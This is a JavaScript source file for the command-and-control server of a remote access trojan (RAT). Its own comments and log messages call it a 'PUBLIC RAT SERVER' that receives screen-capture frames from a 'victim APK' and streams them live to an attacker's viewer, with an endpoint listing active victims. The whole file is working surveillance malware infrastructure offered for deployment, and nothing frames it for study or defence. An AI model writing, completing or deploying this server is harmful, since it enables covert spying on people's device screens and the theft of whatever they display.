const express = require('express');
const multer = require('multer');
const cors = require('cors');
const path = require('path');

const app = express();
const port = 8080;

// Middleware
app.use(cors());
app.use(express.json({limit: '10mb'}));
app.use(express.static(__dirname));

// Storage
const sessions = {};
const upload = multer({ storage: multer.memoryStorage() });

// POST /stream - Victim sends frames
app.post('/stream', upload.single('image'), (req, res) => {
  const deviceId = req.headers['x-screen-id'] || 'unknown';
  
  if (!sessions[deviceId]) {
    sessions[deviceId] = { frames: [], lastSeen: Date.now() };
  }
  
  if (req.file) {
    sessions[deviceId].frames.push(req.file.buffer);
    if (sessions[deviceId].frames.length > 5) {
      sessions[deviceId].frames.shift();
    }
    sessions[deviceId].lastSeen = Date.now();
  }
  
  res.status(200).send();
});

// GET /view?device=ID - Live stream
app.get('/view', (req, res) => {
  const deviceId = req.query.device;
  if (sessions[deviceId] && sessions[deviceId].frames.length > 0) {
    const frame = sessions[deviceId].frames[sessions[deviceId].frames.length - 1];
    res.set('Content-Type', 'image/jpeg');
    res.send(frame);
  } else {
    res.status(404).send();
  }
});

// GET /devices - List victims
app.get('/devices', (req, res) => {
  const active = Object.keys(sessions)
    .filter(id => Date.now() - sessions[id].lastSeen < 30000)
    .map(id => ({id, frames: sessions[id].frames.length}));
  res.json(active);
});

// Cleanup every 30s
setInterval(() => {
  const now = Date.now();
  for (let id in sessions) {
    if (now - sessions[id].lastSeen > 60000) delete sessions[id];
  }
}, 30000);

// Serve viewer
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'viewer.html'));
});

app.listen(port, () => {
  console.log('🔥 PUBLIC RAT SERVER LIVE');
  console.log('📱 Victim APK URL: https://YOUR_REPL_NAME.YOUR_USERNAME.repl.co/stream');
  console.log('👁️ Viewer: https://YOUR_REPL_NAME.YOUR_USERNAME.repl.co');
});

console.log('Server starting...');
